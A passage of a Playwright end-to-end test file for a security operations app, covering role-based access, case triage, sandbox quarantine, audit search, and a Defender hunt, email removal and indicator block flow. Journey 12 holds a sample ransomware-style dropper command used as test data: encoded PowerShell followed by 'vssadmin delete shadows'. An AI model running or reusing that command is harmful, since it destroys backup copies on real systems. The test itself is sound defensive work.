    // 2. SocViewer must get 403 on /cyberbro and not see the Live Intel card
    const viewerLogin = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'viewer.demo@contoso.com',
      displayName: 'Viewer Demo',
      entraGroupGuids: [ENTRA_GROUPS.SOC_VIEWER]
    });
    expect(viewerLogin.acsStatus).toBe(302);
    await expect(page.locator('#navItemCyberbro')).toBeHidden();
    const viewerCyberbro = await page.request.get('/cyberbro');
    expect(viewerCyberbro.status(), 'SocViewer /cyberbro must return 403').toBe(403);

    // 3. Sign in as SocAnalyst and walk through the Interactive Guided Demo -> Live Preview iframe
    await signOut(page);
    await expect(page.getByTestId('auth-gate')).toBeVisible();

    const analystLogin = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'analyst.demo@contoso.com',
      displayName: 'Analyst Demo',
      entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST]
    });
    expect(analystLogin.acsStatus).toBe(302);
    await expect(page.getByTestId('overview')).toBeVisible();
    await expect(page.locator('#navItemCyberbro')).toBeVisible();

    // Start the Guided Demo. It leaves alone what somebody has begun to type.
    await openWorkspace(page, 'analystFormsGrid');
    await page.fill('#caseTitle', 'Half a report');
    await page.getByTestId('auth-pill').click();
    await page.getByTestId('start-demo-btn').click();
    await expect(page.getByTestId('demo-banner')).toBeVisible();

    // Step 1: Load & Triage sample IoCs
    await page.getByTestId('demo-next-btn').click();
    await expect(page.locator('#triageSummaryCard')).toContainText('Case CASE-');
    await expect(page.getByTestId('cases-body')).toContainText('Demo: Suspected Credential Phishing Alert');
    await expect(page.locator('#caseTitle')).toHaveValue('Half a report');

    // Threat intelligence is off here. The tour leaves it out, and nothing that cannot work is offered.
    await expect(page.locator('#demoStepTitle')).toHaveText('Step 2 of 2: find the record');
    await openWorkspace(page, 'cyberbroCard');
    await expect(page.getByTestId('intel-off')).toBeVisible();
    await expect(page.locator('#quickIntelForm')).toBeHidden();
    await openWorkspace(page, 'analystFormsGrid');
    await expect(page.locator('#runCyberbro')).toBeHidden();

    // The page of the analyser can be opened in a tab of its own, which the ledger notes
    const analyser = await page.request.get('/cyberbro');
    expect(await analyser.text()).toContain('Threat intelligence is turned off');
    await openWorkspace(page, 'auditCard');
    await page.locator('#verifyAuditBtn').click();
    await expect(page.getByTestId('audit-body')).toContainText('cyberbro.live_ui.open');
  });

  test('Journey 10 — Enterprise Control Plane KPI Strip, Case Inspector Drawer & Table Filters', async ({
    page
  }) => {
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'enterprise.ops@contoso.com',
      displayName: 'Enterprise SOC Operator',
      entraGroupGuids: [ENTRA_GROUPS.DETONATION_OPERATOR]
    });
    expect(login.acsStatus).toBe(302);

    // Create a case so we can inspect it via the slide-over Case Inspector drawer (unique per attempt so retries stay isolated)
    const runId = Date.now().toString(36);
    const title = `Enterprise Drawer Inspection Case ${runId}`;
    const chloeEmail = `chloe.${runId}@contoso.com`;
    const cleoEmail = `cleo.${runId}@contoso.com`;
    const newsletterTag = `Newsletter-${runId}`;
    await openWorkspace(page, 'analystFormsGrid');
    await page.fill('#caseTitle', title);
    await page.fill('#rawInput', 'Observed beacon to 198.51.100.42 referencing CVE-2026-9901');
    await page.uncheck('#runPhishing');
    await page.uncheck('#runCyberbro');
    await page.click('#caseForm button[type="submit"]');

    await expect(page.locator('#triageSummaryCard')).toContainText('Case CASE-');
    await openWorkspace(page, 'casesCard');
    const caseRow = page.getByTestId('cases-body').locator('tr', { hasText: title });
    await expect(caseRow).toBeVisible();

    // Open Case Inspector Drawer via Inspect button and exercise tabs (ServiceNow / Sentinel blade)
    await caseRow.getByTestId('inspect-case-btn').click();
    const drawer = page.getByTestId('case-detail-drawer');
    await expect(drawer).toBeVisible();
    await expect(drawer).toContainText(title);
    await expect(drawer).toContainText('198[.]51[.]100[.]42');
    await expect(drawer).toContainText('CVE-2026-9901');
    await drawer.getByRole('tab', { name: /Raw JSON/i }).click();
    await expect(drawer).toContainText('"caseId"');

    // Close drawer with Escape key
    await page.keyboard.press('Escape');
    await expect(drawer).not.toBeVisible();

    // Verify Kasm-style Browser Profile Launcher shelf is visible for DetonationOperator
    await openWorkspace(page, 'chambersCard');
    await expect(page.getByTestId('kasm-launcher-shelf')).toBeVisible();

    // Open Global Command Palette (Jira / Atlassian Cmd+K) and search for the new case
    await page.getByTestId('cmd-palette-btn').click();
    const cmdModal = page.getByTestId('cmd-palette-modal');
    await expect(cmdModal).toBeVisible();
    await page.getByTestId('cmd-palette-input').fill('Enterprise Drawer');
    await expect(cmdModal).toContainText(title);
    await page.keyboard.press('Escape');
    await expect(cmdModal).not.toBeVisible();

    // Open Account Popover (Okta / Entra style) and verify session identity metadata
    await page.getByTestId('auth-pill').click();
    const popover = page.getByTestId('account-popover');
    await expect(popover).toBeVisible();
    await expect(popover).toContainText('enterprise.ops@contoso.com');
    await page.keyboard.press('Escape');
    await expect(popover).not.toBeVisible();

    // A lead sees who has how many cases, and opens those of one person, the oldest first
    const chloeEscaped = encodeURIComponent(chloeEmail);
    await page.request.patch(`/api/v1/cases/${await page.getByTestId('inspect-case-btn').first().getAttribute('data-case-id')}`, { headers: { 'X-Requested-With': 'NineLives' }, data: { assignedTo: chloeEmail } });
    await openWorkspace(page, 'overviewView');
    await page.click('#refreshAllBtn');
    await page.getByTestId('team-list').getByRole('button', { name: new RegExp(`${chloeEmail.replace(/\./g, '\\.')}.*1 active case`) }).click();
    await expect(page).toHaveURL(new RegExp(`#casesCard\\?assignee=${chloeEscaped.replace(/\./g, '\\.')}&sort=created$`));
    await expect(page.getByTestId('cases-body').locator('tr')).toHaveCount(1);
    await expect(page.locator('#casesPageInfo')).toHaveText('Showing 1 of 1 case, oldest first.');

    // Each case leads to what the ledger has about it, in words that say what happened
    await page.getByTestId('inspect-case-btn').click();
    await page.getByRole('tab', { name: /^Activity/ }).click();
    await page.getByTestId('case-ledger-btn').click();
    await expect(page.locator('#auditFilter')).toHaveValue(/^CASE-/);
    await expect(page.locator('#auditFilter')).toBeFocused();
    await expect(page).toHaveURL(/#auditCard\?q=CASE-/);
    await expect(page.locator('#auditBody')).toContainText(`Assigned to ${chloeEmail}`);

    // A link with a name of the API works, and one that does not exist is not passed over in silence
    await page.goto(`/#casesCard?assignedTo=${chloeEscaped}`);
    await expect(page.getByTestId('cases-body').locator('tr')).toHaveCount(1);
    await page.goto('/#casesCard?owner=chloe');
    await expect(page.locator('#toastRegion')).toContainText('This link has a filter that does not exist, so it was left out: owner.');

    // Several cases go to one person in one step. A name that nobody has signed in with is asked about first.
    await page.locator('#caseAssigneeFilter').selectOption(chloeEmail);
    await expect(page.getByTestId('cases-body').locator('tr')).toHaveCount(1);
    await page.locator('#selectAllCases').check();
    await page.getByLabel('Assign to').fill(cleoEmail);
    await page.getByRole('button', { name: 'Assign', exact: true }).click();
    await expect(page.locator('#selectionUnknown')).toContainText(`Nobody called ${cleoEmail} has signed in`);
    await page.getByRole('button', { name: 'Assign Anyway' }).click();
    await expect(page.locator('#toastRegion')).toContainText(`1 case assigned to ${cleoEmail}.`);
    await expect(page.locator('#selectionBar')).toBeHidden();
    await page.locator('#caseAssigneeFilter').selectOption('all');
    await page.fill('#caseFilter', cleoEmail);
    await expect(page.getByTestId('cases-body').locator('.queue-assignee')).toHaveText([cleoEmail]);

    // Closing several cases leaves those of colleagues alone, and Cancel leads back to the bar
    await page.locator('#selectAllCases').check();
    await page.getByRole('button', { name: 'Close Cases…' }).click();
    const closing = page.getByTestId('close-selection');
    await expect(closing).toContainText('1 case belongs to colleagues and stays open.');
    await expect(closing.getByRole('button', { name: 'Close 0 Cases' })).toBeDisabled();
    await closing.getByRole('button', { name: 'Cancel' }).click();
    await expect(page.locator('#selectionBar')).toBeVisible();
    await expect(page.getByRole('button', { name: 'Close Cases…' })).toBeFocused();
    await page.getByRole('button', { name: 'Clear Selection' }).click();
    for (const nTitle of [`${newsletterTag} one`, `${newsletterTag} two`]) await page.request.post('/api/v1/cases', { headers: { 'X-Requested-With': 'NineLives' }, data: { title: nTitle, rawInput: 'text', runCyberbro: false } });
    await page.fill('#caseFilter', newsletterTag);
    await expect(page.getByTestId('cases-body').locator('tr')).toHaveCount(2);
    await page.locator('#selectAllCases').check();
    await page.getByRole('button', { name: 'Close Cases…' }).click();
    await closing.getByLabel('Classification').selectOption('FalsePositive');
    await closing.getByLabel('Finding (added to each case)').fill('People have subscribed to them.');

    // New reports push a case off the page, and a session ends. The finding stays with the cases that it was written for.
    await page.fill('#caseFilter', cleoEmail);
    await expect(page.getByTestId('cases-body').locator('.queue-assignee')).toHaveText([cleoEmail]);
    await expect(closing.getByRole('button', { name: 'Close 2 Cases' })).toBeVisible();
    await expect(closing).toContainText(`2 of them are not in this list: ${newsletterTag} `);
    await page.reload();
    await expect(closing.getByLabel('Finding (added to each case)')).toHaveValue('People have subscribed to them.');
    await page.fill('#caseFilter', newsletterTag);
    await expect(page.getByTestId('cases-body').locator('tr')).toHaveCount(2);
    await closing.getByRole('button', { name: 'Close 2 Cases' }).click();
    await expect(page.locator('#toastRegion')).toContainText('2 cases closed.');
    await expect(page.getByTestId('cases-body')).toContainText('No cases match these filters.');
    await expect(closing).toBeHidden();
    await expect(closing.getByLabel('Finding (added to each case)')).toHaveValue('');

    // The report of a period leads to its cases, with the mouse and with the keyboard
    await openWorkspace(page, 'reportsCard');
    await expect(page.locator('#reportHeading')).toHaveText(/^Cases that came in from \d{4}-\d\d-\d\d to \d{4}-\d\d-\d\d \(UTC\)$/);
    const received = await page.getByTestId('report-figures').getByRole('button').first().innerText();
    await expect(page.locator('.chart-column')).toHaveCount(30);
    await page.locator('.chart-column').first().focus();
    await page.keyboard.press('End');
    await expect(page.locator('.chart-column').last()).toBeFocused();
    await expect(page.locator('.chart-tip')).toContainText(/\b\d+ cases?,\s+\d+ confirmed threat/);
    // A run that crosses 00:00 UTC legitimately splits cases across yesterday's and today's UTC bar, so sum all 30 daily bars.
    const chartTotal = await page.locator('.chart-column').evaluateAll((cols) =>
      cols.reduce((sum, col) => {
        const m = (col.getAttribute('aria-label') || '').match(/:\s*(\d+)\s+cases?/i);
        return sum + (m ? Number(m[1]) : 0);
      }, 0)
    );
    expect(chartTotal).toBe(Number(received.replace(/,/g, '')));
    await page.locator('#reportPeriod').selectOption('own');
    await expect(page).toHaveURL(/#reportsCard\?period=own&from=\d{4}-\d\d-\d\d&to=\d{4}-\d\d-\d\d$/);
    await page.reload();
    await expect(page.locator('.chart-column')).toHaveCount(30);
    await page.getByTestId('report-figures').getByRole('button', { name: received, exact: true }).first().click();
    await expect(page).toHaveURL(/#casesCard\?status=all&from=/);
    await expect(page.locator('#casesPageInfo')).toContainText(`of ${received} case`);

    // Filter audit log by outcome and expand an audit row (Datadog / Elastic explorer)
    await openWorkspace(page, 'auditCard');
    await page.selectOption('#auditOutcomeFilter', 'Success');
    await expect(page.getByTestId('audit-body')).toContainText('Success');
    await page.getByTestId('audit-body').locator('tr').first().click();
    await expect(page.getByTestId('audit-body')).toContainText('Previous hash');

    // The search covers the whole ledger, and details open without a mouse
    await page.selectOption('#auditOutcomeFilter', 'all');
    await page.fill('#auditFilter', 'PLATFORM.startup');
    await expect(page.locator('#auditPageInfo')).toHaveText('Showing the newest 1 of 1 matching entries.');
    await expect(page.getByTestId('audit-body')).toContainText('platform.startup');
    const details = page.getByRole('button', { name: /Details of entry \d+/ });
    await details.focus();
    await page.keyboard.press('Enter');
    await expect(page.getByTestId('audit-body')).toContainText('Is native aot');
    await expect(details).toBeFocused();
    await expect(details).toHaveAttribute('aria-expanded', 'true');
    // What one person has done, and not what others have done with them
    await page.fill('#auditFilter', '');
    // Safari does not put the focus on a button that somebody clicks, so this is about the keyboard
    await page.getByRole('button', { name: 'Only This Actor' }).press('Enter');
    const everybody = page.getByRole('button', { name: 'show everybody again' });
    await expect(everybody).toBeFocused();
    expect(page.url()).toContain('actor=');
    await page.reload();
    await everybody.press('Enter');
    await expect(page.locator('#auditFilter')).toBeFocused();
    expect(page.url()).not.toContain('actor=');
    await page.fill('#auditFilter', 'PLATFORM.startup');
    await expect(page.getByTestId('audit-body')).toContainText('platform.startup');
    // Who did what on a day, for an auditor (read the startup entry's actual UTC date so crossing 00:00 UTC stays green)
    const startupRowText = await page.getByTestId('audit-body').locator('tr').first().innerText();
    const startupDay = startupRowText.match(/\d{4}-\d{2}-\d{2}/)?.[0] ?? new Date().toISOString().slice(0, 10);
    await page.fill('#auditTo', '2026-01-31');
    await expect(page.getByTestId('audit-body')).toContainText('No matching audit entries.');
    await page.fill('#auditTo', '');
    await page.fill('#auditFrom', startupDay);
    await expect(page.getByTestId('audit-body')).toContainText('platform.startup');
    await expect(page.getByTestId('export-audit-csv')).toHaveAttribute('href', `/api/v1/audit/export.csv?q=PLATFORM.startup&from=${startupDay}`);
    expect(page.url()).toContain(`from=${startupDay}`);
    await page.fill('#auditFrom', '');
    await page.fill('#auditFilter', 'no such entry');
    await expect(page.getByTestId('audit-body')).toContainText('No matching audit entries.');
  });

  test('Journey 11 — PlatformAdmin Workspace Quarantine, Access Lockout, Release & Burn Controls', async ({
    page
  }) => {
    // 1. DetonationOperator must NOT see the Admin Quarantine bar or Quarantine button
    const opLogin = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'op.quarantine@contoso.com',
      displayName: 'Operator Quarantine Check',
      entraGroupGuids: [ENTRA_GROUPS.DETONATION_OPERATOR]
    });
    expect(opLogin.acsStatus).toBe(302);
    await openWorkspace(page, 'chambersCard');
    await expect(page.getByTestId('admin-quarantine-bar')).toBeHidden();

    // Launch a workspace as DetonationOperator via API
    const launchResp = await page.request.post('/api/v1/chambers/launch', {
      headers: {
        'X-Requested-With': 'NineLives',
        'Content-Type': 'application/json'
      },
      data: {
        caseId: 'CASE-ADHOC',
        targetUrl: 'https://93.184.216.34/suspect',
        browserProfile: 'Chromium',
        ttlMinutes: 15
      }
    });
    expect(launchResp.status()).toBe(201);
    const launched = (await launchResp.json()) as { chamberId: string };

    // Operator cannot quarantine via API (403 Forbidden)
    const opQuarantineResp = await page.request.post(`/api/v1/chambers/${encodeURIComponent(launched.chamberId)}/quarantine`, {
      headers: {
        'X-Requested-With': 'NineLives',
        'Content-Type': 'application/json'
      },
      data: { reason: 'Unauthorised quarantine attempt' }
    });
    expect(opQuarantineResp.status()).toBe(403);

    // 2. Sign out and sign in as PlatformAdmin
    await signOut(page);
    const adminLogin = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'admin.quarantine@contoso.com',
      displayName: 'Admin Quarantine Controller',
      entraGroupGuids: [ENTRA_GROUPS.PLATFORM_ADMIN]
    });
    expect(adminLogin.acsStatus).toBe(302);

    await openWorkspace(page, 'chambersCard');
    await expect(page.getByTestId('admin-quarantine-bar')).toBeVisible();

    const row = page.getByTestId('chambers-body').locator('tr', { hasText: launched.chamberId });
    await expect(row).toBeVisible();
    await expect(row.getByTestId('quarantine-chamber-btn')).toBeVisible();

    // Quarantine the workspace via the UI button
    await expect(async () => {
      await row.getByTestId('quarantine-chamber-btn').click();
      await expect(page.getByTestId('quarantine-reason-input')).toBeFocused({ timeout: 500 });
    }).toPass();
    await expect(page.getByTestId('quarantine-form')).toContainText('op.quarantine@contoso.com started it. Nobody can open it until an administrator releases it.');
    await page.getByTestId('quarantine-confirm-btn').click();
    await expect(page.getByTestId('quarantine-form')).toContainText('Fill in this field.');
    await page.getByTestId('quarantine-reason-input').fill('Suspected data exfiltration during detonation');
    await page.getByTestId('quarantine-confirm-btn').click();
    await expect(row).toContainText('Quarantined');
    await expect(row).toContainText('Suspected data exfiltration during detonation');
    await expect(row.getByTestId('release-chamber-btn')).toBeVisible();
    await expect(row.getByTestId('open-chamber-btn')).toHaveCount(0);

    // Verify token minting is locked (423 Locked) while quarantined
    const lockedTok = await page.request.post(`/api/v1/chambers/${encodeURIComponent(launched.chamberId)}/token`, {
      headers: { 'X-Requested-With': 'NineLives', 'Content-Type': 'application/json' }
    });
    expect(lockedTok.status()).toBe(423);

    // Release back to Running, verify Open Chamber reappears, then Burn cleanly
    await row.getByTestId('release-chamber-btn').click();
    await expect(row).toContainText('Running');
    await expect(row.getByTestId('open-chamber-btn')).toBeVisible();

    // It is the chamber of somebody else, so one click only asks. The list does not take one while it is moving.
    await expect(async () => {
      await row.getByTestId('burn-chamber-btn').click();
      await expect(page.getByTestId('chambers-body')).toContainText('started it. Everything in the browser will be lost.', { timeout: 500 });
    }).toPass();
    await expect(row).toContainText('Running');
    await page.getByTestId('burn-confirm-btn').click();
    await expect(row).toContainText('Burned');
    await expect(page.getByTestId('audit-body')).toContainText('chamber.quarantine');
  });

  test('Journey 12 — Defender XDR Exposure Hunt, ATT&CK Mapping, STIX Export & Confirmed Tenant-Wide Block', async ({
    page
  }) => {
    const login = await loginViaSamlPost(page, E2E_BASE_URL, {
      email: 'response.admin@contoso.com',
      displayName: 'Response Admin',
      entraGroupGuids: [ENTRA_GROUPS.PLATFORM_ADMIN]
    });
    expect(login.acsStatus).toBe(302);

    const headers = { 'X-Requested-With': 'NineLives' };
    const title = 'Invoice lure with PowerShell dropper';
    const created = await page.request.post('/api/v1/cases', {
      headers,
      data: {
        title,
        rawInput: 'User clicked https://invoice-update.example/login then ran the attachment. Sender used https://login.microsoftonline.com/',
        severity: 'High',
        runCyberbro: false,
        runPhishingInspection: false
      }
    });
    const { caseId } = (await created.json()) as { caseId: string };
    const dropper = 'powershell -NoProfile -EncodedCommand SQBFAFgA; vssadmin delete shadows /all /quiet';
    const analyzed = await page.request.post('/api/v1/artifacts/analyze', {
      headers,
      data: { caseId, fileName: 'invoice.pdf.exe', contentBase64: Buffer.from(dropper).toString('base64'), runCyberbroHashLookup: false }
    });
    expect(analyzed.status()).toBe(200);

    // Stand in for Microsoft Graph and Defender: the stored case plus the result the API would add
    const respondWith = async (route: Route, addition: object) => {
      const stored = await (await page.request.get(`/api/v1/cases/${caseId}`)).json();
      await route.fulfill({ json: { ...stored, ...addition } });
    };
    const exposure = {
      huntedAtUtc: new Date().toISOString(),
      huntedBy: 'response.admin@contoso.com',
      lookbackDays: 30,
      deviceCount: 1,
      userCount: 3,
      truncated: false,
      notSearched: [
        { defangedValue: 'login[.]microsoftonline[.]com', reason: 'shared platform' },
        ...Array.from({ length: 7 }, (_, i) => ({ defangedValue: `logo${i}[.]example`, reason: 'found harmless' }))
      ],
      sightings: [
        { source: 'Link in email', user: 'cara@contoso.com', indicator: 'https://invoice-update.example/login', hits: 1, lastSeenUtc: new Date().toISOString() },
        { source: 'Link in email', user: 'Ana@contoso.com', indicator: 'https://invoice-update.example/login', hits: 1, lastSeenUtc: new Date().toISOString() },
        { source: 'Link clicked', user: 'ana@contoso.com', indicator: 'https://invoice-update.example/login', hits: 3, lastSeenUtc: new Date().toISOString() },
        { source: 'File on device', device: 'LAPTOP-7F2K', user: 'ben@contoso.com', indicator: 'a3f5c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b999', hits: 1, lastSeenUtc: new Date().toISOString() }
      ]
    };
    await page.route('**/defender/hunt', (route) => respondWith(route, { exposure }));
    let blockRequest: { indicators: string[]; reason: string } | undefined;
    await page.route('**/defender/block', (route) => {
      blockRequest = route.request().postDataJSON();
      return respondWith(route, {
        exposure,
        defenderBlocks: blockRequest!.indicators.map((value) => ({
          value,
          type: 'Url',
          succeeded: true,
          indicatorId: '994',
          action: 'Block',
          expiresAtUtc: new Date(Date.now() + 30 * 86_400_000).toISOString(),
          requestedBy: 'response.admin@contoso.com',
          requestedAtUtc: new Date().toISOString()
        }))
      });
    });

    await openWorkspace(page, 'casesCard');
    await page.locator('#refreshAllBtn').click();
    await page.getByTestId('cases-body').locator('tr', { hasText: title }).getByTestId('inspect-case-btn').click();
    const drawer = page.getByTestId('case-detail-drawer');

    // ATT&CK techniques come from the analyser's evidence, and the case exports as STIX
    await expect(drawer.getByTestId('attack-techniques')).toContainText('T1059.001');
    await expect(drawer.getByTestId('attack-techniques')).toContainText('T1490');
    const tooWide = await drawer.getByTestId('attack-techniques').evaluate((list) => [list, ...list.querySelectorAll('*')].filter((e) => e.scrollWidth > e.clientWidth && getComputedStyle(e).display !== 'inline').length);
    expect(tooWide, 'The evidence of a technique must stay inside the drawer').toBe(0);
    await expect(drawer.locator('.technique-evidence').first()).toHaveCSS('display', 'block');
    const stix = await page.request.get(await drawer.getByTestId('export-stix-link').getAttribute('href') ?? '');
    expect(stix.status()).toBe(200);
    expect(((await stix.json()) as { type: string }).type).toBe('bundle');

    // The document for people without access is a file, and nothing in it works
    const saving = page.waitForEvent('download');
    await drawer.getByTestId('export-report-link').click();
    const report = await saving;
    expect(report.suggestedFilename()).toMatch(/^CASE-.*-report\.html$/);
    const reader = await page.context().browser()!.newPage();
    await reader.setContent(readFileSync(await report.path(), 'utf8'));
    await expect(reader.getByRole('heading', { name: 'Why the automated verdict' })).toBeVisible();
    await expect(reader.locator('main')).toContainText('hxxps://invoice-update[.]example/login');
    expect(await reader.locator('a, script, img, form').count()).toBe(0);
    await reader.close();

    // Hunt
    await drawer.getByTestId('drawer-tab-response').click();
    await drawer.getByTestId('defender-hunt-btn').click();
    await expect(drawer.getByTestId('defender-exposure')).toContainText('1 device and 2 users');
    await expect(drawer.getByTestId('defender-exposure')).toContainText('hxxps://invoice-update[.]example/login');
    await expect(drawer.getByTestId('defender-exposure')).toContainText('login[.]microsoftonline[.]com (shared platform)');
    await expect(page.locator('#exposureSummary')).toBeFocused();
    await expect(page.locator('#exposureSummary')).toHaveText('1 device and 2 users had contact with these indicators in the last 30 days. 1 user only received an email. Indicators not searched: 8.');
    await expect(drawer).toContainText('logo4[.]example and 2 more (found harmless)');
    await expect(drawer.getByText('cara@contoso.com')).toBeHidden();
    await drawer.getByRole('button', { name: 'Show All 4 Rows' }).click();
    await expect(drawer.getByText('cara@contoso.com')).toBeVisible();

    // Blocking needs a selection, a reason and an explicit confirmation
    // Who else got the email. What only looks like it is not counted as a copy.
    const copy = (recipient: string, more: object = {}) => ({
      networkMessageId: 'n-1', recipient, sender: 'hr@invoice-update.example', subject: 'Your invoice', receivedAtUtc: new Date().toISOString(),
      location: 'Inbox/folder', matchedBy: ['message'], isCertain: true, isInMailbox: true, ...more
    });
    const emailCopies = {
      searchedAtUtc: new Date().toISOString(), searchedBy: 'response.admin@contoso.com', lookbackDays: 30, truncated: false, termsOmitted: 0,
      copies: [
        copy('quarantined@contoso.com', { location: 'Quarantine', isInMailbox: false }),
        copy('ceo@contoso.com', { networkMessageId: 'n-2', subject: 'Minutes of our meeting', matchedBy: ['link'], isCertain: false }),
        ...Array.from({ length: 11 }, (_, i) => copy(`user${i}@contoso.com`))
      ]
    };
    await page.route('**/defender/emails', (route) => respondWith(route, { exposure, emailCopies }));
    const copies = drawer.getByTestId('email-copies');
    await copies.getByTestId('email-copies-btn').click();
    await expect(copies.locator('#emailCopiesSummary')).toHaveText('11 copies in 11 mailboxes in the last 30 days. 1 other email looks similar and needs a check.');
    await expect(copies.locator('#emailCopiesSummary')).toBeFocused();
    await expect(copies.locator('tbody tr').first()).toContainText('user0@contoso.com');
    await expect(copies.locator('tbody tr').last()).toBeHidden();
    await copies.getByRole('button', { name: 'Show All 13 Rows' }).click();
    await expect(copies.locator('tbody tr').last()).toContainText('Quarantine, not in the mailbox');
    await expect(copies.locator('tbody tr', { hasText: 'ceo@contoso.com' })).toContainText('Link to the same site');

    // Removing them is off until the deployment allows it
    expect(await copies.getByRole('checkbox').count()).toBe(0);
    await page.route('**/healthz', async (route) => route.fulfill({ json: { ...(await (await page.request.get('/healthz')).json()), defenderEnabled: true, emailRemovalEnabled: true } }));
    const moves: { copies: { recipient: string }[]; reason: string }[] = [];
    await page.route('**/defender/emails/*', (route) => {
      moves.push(route.request().postDataJSON());
      const removes = route.request().url().endsWith('/remove');
      const changed = emailCopies.copies.map((c) => moves[0].copies.some((m) => m.recipient === c.recipient)
        ? { ...c, removedAtUtc: new Date().toISOString(), removedBy: 'response.admin@contoso.com', ...(removes ? {} : { returnedAtUtc: new Date().toISOString(), returnedBy: 'response.admin@contoso.com' }) }
        : c);
      return respondWith(route, { exposure, emailCopies: { ...emailCopies, copies: changed } });
    });
    const health = page.waitForResponse('**/healthz');
    await page.locator('#refreshAllBtn').evaluate((button: HTMLButtonElement) => button.click());
    await (await health).finished();
    await expect(page.locator('#toastRegion')).toContainText('Everything is up to date.');
    await copies.getByTestId('email-copies-btn').click();
    await expect(copies.getByRole('checkbox', { includeHidden: true })).toHaveCount(12);

    // Only the certain ones are selected beforehand, also in the rows that are not shown yet
    await expect(copies.getByTestId('email-removal-form')).toContainText('11 of 12 emails selected');
    await expect(copies.getByTestId('email-review-btn')).toBeDisabled();
    await copies.getByLabel(/^Reason for the removal/).fill('Confirmed phishing');
    await copies.getByLabel(/^Reason for the removal/).press('Enter');
    const removal = copies.getByTestId('email-removal-confirm');
    await expect(removal.locator('h4')).toHaveText('Remove 11 emails from 11 mailboxes?');
    await expect(removal.locator('h4')).toBeFocused();
    await expect(removal).not.toContainText('only look');
    await expect(removal).not.toContainText('found nothing harmful');
    await removal.getByRole('button', { name: 'Go Back' }).click();
    await copies.getByRole('button', { name: 'Select All' }).click();
    await copies.getByTestId('email-review-btn').click();
    await expect(removal).toContainText('One of them only looks similar');
    expect(moves).toHaveLength(0);
    await removal.getByTestId('email-remove-btn').click();
    await expect(copies.locator('#emailCopiesSummary')).toHaveText('No remaining confirmed copies in these results. 12 emails were removed.');
    expect(moves[0].copies).toHaveLength(12);
    expect(moves[0].reason).toBe('Confirmed phishing');

    // A mistake can be undone
    await copies.getByRole('button', { name: 'Put All 12 Back' }).click();
    await copies.getByTestId('email-return-form').locator('input').fill('It was the real invoice');
    await copies.getByTestId('email-return-btn').click();
    await expect(copies.getByTestId('email-removal-form')).toContainText('0 of 12 emails selected');
    expect(moves[1].copies).toHaveLength(12);

    // Somebody can report a real email of a colleague to have it deleted, so this is said before it is removed
    await page.route('**/defender/emails', (route) => respondWith(route, { exposure, emailCopies, verdict: 'Benign' }));
    await copies.getByTestId('email-copies-btn').click();
    await copies.getByRole('button', { name: 'Select All' }).click();
    await copies.getByLabel(/^Reason for the removal/).fill('Reported as fake');
    await copies.getByTestId('email-review-btn').click();
    await expect(removal).toContainText('NineLives found nothing harmful in this email.');
    await removal.getByRole('button', { name: 'Go Back' }).click();
    await page.unroute('**/healthz');

    const form = drawer.getByTestId('defender-block-form');
    const reviewBtn = form.getByTestId('defender-review-btn');
    await expect(reviewBtn).toBeDisabled();
    await expect(form.locator('input[value="login.microsoftonline.com"]')).toBeDisabled();
    await form.locator('input[value="https://invoice-update.example/login"]').check();
    await expect(reviewBtn).toBeDisabled();
    await form.locator('input[name=reason]').fill('Confirmed credential phishing');

    // Repeated Enter must stop at the review step
    await form.locator('input[name=reason]').press('Enter');
    await page.keyboard.press('Enter');
    const confirmation = drawer.getByTestId('defender-block-confirm');
    await expect(confirmation).toContainText('Block 1 indicator on every managed device?');
    await expect(confirmation).toContainText('1 person or device had contact in the last 30 days');
    await expect(confirmation).not.toContainText('Many people use one of these');
    await expect(confirmation).toContainText('30 days');
    expect(blockRequest).toBeUndefined();
    await confirmation.getByTestId('defender-block-btn').click();
    await expect(drawer.getByTestId('defender-blocks')).toContainText('Blocked');
    expect(blockRequest).toEqual({ indicators: ['https://invoice-update.example/login'], reason: 'Confirmed credential phishing' });

    // The blocked indicator is no longer offered
    await expect(form.locator('input[value="https://invoice-update.example/login"]')).toBeDisabled();

    // The real API refuses to block a platform the whole tenant depends on
    await page.unroute('**/defender/block');
    const refused = await page.request.post(`/api/v1/cases/${caseId}/defender/block`, {
      headers,
      data: { indicators: ['https://login.microsoftonline.com/'], reason: 'mistake' }
    });
    expect(refused.status()).toBe(400);

    // A mistake must not stay blocked for everybody when the case is closed
    let unblockRequest: { indicators: string[]; reason: string } | undefined;
    await page.route('**/defender/unblock', (route) => {
      unblockRequest = route.request().postDataJSON();
      return respondWith(route, {
        status: 'Closed',
        defenderBlocks: [{
          value: unblockRequest!.indicators[0], type: 'Url', succeeded: true, indicatorId: '994', action: 'Block', requestedBy: 'response.admin@contoso.com',
          requestedAtUtc: new Date().toISOString(), expiresAtUtc: new Date(Date.now() + 86_400_000).toISOString(), removedAtUtc: new Date().toISOString(), removedBy: 'response.admin@contoso.com'
        }]
      });
    });
    await drawer.getByRole('button', { name: 'Remove the block of hxxps://invoice-update[.]example/login' }).click();
    await expect(drawer.getByTestId('defender-unblock-form').locator('input')).toBeFocused();
    await drawer.getByTestId('defender-unblock-form').getByRole('button', { name: 'Cancel' }).click();
    await drawer.getByTestId('drawer-tab-overview').click();
    await drawer.getByTestId('case-close-btn').click();
    const closing = drawer.getByTestId('case-close-form');
    await closing.getByLabel('Classification').selectOption('TruePositive');
    await expect(closing.getByTestId('close-unblock')).toBeHidden();
    await closing.getByLabel('Classification').selectOption('FalsePositive');
    await closing.getByLabel('Also remove the block of hxxps://invoice-update[.]example/login on every device').check();
    await closing.getByLabel('What did you find?').fill('A survey of our own.');
    await closing.getByTestId('case-close-confirm-btn').click();
    await expect(page.locator('.toast').filter({ hasText: 'Case closed. 1 block removed.' })).toBeVisible();
    expect(unblockRequest).toEqual({ indicators: ['https://invoice-update.example/login'], reason: 'A survey of our own.' });
    await drawer.getByTestId('drawer-tab-response').click();
    await expect(drawer.getByTestId('defender-blocks')).toContainText('Removed');
  });

  test('Journey 13 — Case Link from a Sentinel Comment Survives Sign-In', async ({ page }) => {
    const analyst = { email: 'link.analyst@contoso.com', displayName: 'Link Analyst', entraGroupGuids: [ENTRA_GROUPS.SOC_ANALYST] };
    await loginViaSamlPost(page, E2E_BASE_URL, analyst);
    const title = 'Opened from a Sentinel incident';
